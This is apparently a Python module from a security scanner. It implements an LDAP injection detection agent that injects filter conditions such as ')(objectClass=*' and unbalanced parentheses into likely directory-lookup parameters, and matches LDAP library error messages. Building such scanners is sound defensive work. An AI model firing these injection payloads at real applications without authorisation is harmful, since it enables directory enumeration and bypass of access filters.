"""LDAP injection agent: a parameter that is concatenated into a directory filter.

Two proofs, both decided in code:

1. **Filter logic.** Extra conditions are added to the filter. Two of them are true for
   every entry, two are false for every entry (see ``logic_oracle``). The conditions use
   ``objectClass``, which every entry has, and a common name that no entry has.
2. **Filter error.** Unbalanced parentheses make the directory library report a bad
   filter, and a harmless value does not.

Read only: the probes are searches, nothing is bound, added or modified.
"""

from __future__ import annotations

import re
from typing import TYPE_CHECKING, List, Optional

from dast.agents import probe_common
from dast.agents.logic_oracle import LogicProbe, broad_match_allowed, prove_error, prove_logic
from dast.ai.agent_base import AgentFinding, VulnAgent
from dast.ai.coordinator import Coordinator
from dast.proxy.plugin_manager import log_event
from dast.scanners.active_checks import _fmt_http_pair, _send
from dast.utils.logger import get_logger

if TYPE_CHECKING:
    import httpx
    from dast.scanners.active_checks import CheckTarget
    from dast.scanners.collaborator import CollaboratorService

logger = get_logger(__name__)

# Values an application looks up in a directory.
PARAM_NAME_RE = re.compile(
    r"user|uid|login|account|name|mail|phone|member|employee|person|people|contact|group|"
    r"dept|department|role|search|query|filter|^q$|^cn$|^dn$|^ou$|^sn$|ldap|directory",
    re.IGNORECASE)
ERROR_RE = re.compile(
    r"javax\.naming\.(?:directory\.)?\w*Exception|com\.sun\.jndi\.ldap|\bLDAPException\b|"
    r"\bldap_(?:search|list|read)(?:_ext)?\(\)|Bad search filter|\bLDAPInvalidFilterError\b|"
    r"\bldap\.FILTER_ERROR\b|ldap3\.core\.exceptions|System\.DirectoryServices|"
    r"search filter is invalid|"
    r"invalid (?:LDAP )?(?:search )?filter syntax|Unbalanced parenthes[ie]s in (?:LDAP )?filter",
    re.IGNORECASE)
_NOBODY = "zqdastnobody"
_MAX_PARAMS = 4


def _logic_probe(value: str) -> LogicProbe:
    # objectClass and "*" sit in one true and one false probe, and so does the negation.
    return LogicProbe(
        true_a=f"{value})(objectClass=*",
        false_a=f"{value})(cn={_NOBODY}",
        true_b=f"{value})(!(cn={_NOBODY})",
        false_b=f"{value})(!(objectClass=*)",
    )


class LdapAgent(VulnAgent):
    name = "LDAP Injection Agent"
    attack_type = "ldap"
    description = (
        "LDAP injection: conditions added to a directory search filter, proven by the "
        "logic of the answers or by a filter syntax error"
    )

    async def run(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        collaborator: Optional["CollaboratorService"] = None,
    ) -> List[AgentFinding]:
        params = [p for p in (target.params or []) if PARAM_NAME_RE.search(p.get("name") or "")]
        for param in params[:_MAX_PARAMS]:
            finding = await self._probe(target, client, param)
            if finding:
                return [finding]
        return []

    async def _probe(self, target: "CheckTarget", client: "httpx.AsyncClient",
                     param: dict) -> Optional[AgentFinding]:
        async def send(value: str) -> Optional["httpx.Response"]:
            return await probe_common.send_probe(target, client, param, value, send=_send)

        value = str(param.get("value") or "")
        breaking = f"{value})((("
        error = await prove_error(send, breaking, f"{value}zqd", ERROR_RE)
        if error is not None:
            return self._finding(
                target, param, breaking, error, None,
                f"Unbalanced parentheses in '{param['name']}' made the directory library reject "
                "the search filter, twice. A harmless value of the same length did not.")

        bases = [value] if value else []
        if broad_match_allowed(target.method, [p.get("name", "") for p in target.params]):
            bases.append("*")
        for base in bases:
            proof = await prove_logic(send, _logic_probe(base))
            if proof:
                return self._finding(
                    target, param, proof.probe.true_a, proof.true_response, proof.false_response,
                    f"Conditions added to '{param['name']}' were evaluated by a directory server. "
                    f"Both conditions that are always true and both that are always false were "
                    f"told apart by: {proof.witness}. The result was the same when repeated in "
                    f"reverse order.\n\nTrue:  {proof.probe.true_a}\nTrue:  {proof.probe.true_b}\n"
                    f"False: {proof.probe.false_a}\nFalse: {proof.probe.false_b}")
        return None

    def _finding(self, target: "CheckTarget", param: dict, payload: str,
                 proof: "httpx.Response", contrast: Optional["httpx.Response"],
                 evidence: str) -> AgentFinding:
        name = param["name"]
        raw_request, raw_response = _fmt_http_pair(proof)
        if contrast is not None:
            evidence += f"\n\nAnswer to a false condition:\n{_fmt_http_pair(contrast)[1][:1500]}"
        log_event("agent", "finding", f"LDAP injection on {target.url} ({name})",
                  url=target.url, finding="LDAP Injection", source="agent")
        return AgentFinding(
            title=f"LDAP Injection in '{name}'",
            severity="high",
            cwe="CWE-90",
            attack_type=self.attack_type,
            evidence=evidence,
            payload=payload,
            parameter=name,
            url=target.url,
            request_method=target.method,
            bypass_validation=True,
            proof_level=3,
            proof_step="filter logic" if contrast is not None else "filter error",
            probe_request=raw_request,
            probe_response=raw_response,
            reasoning="The value is part of the filter text. Escape it (RFC 4515) before use.",
        )


Coordinator.register(LdapAgent)
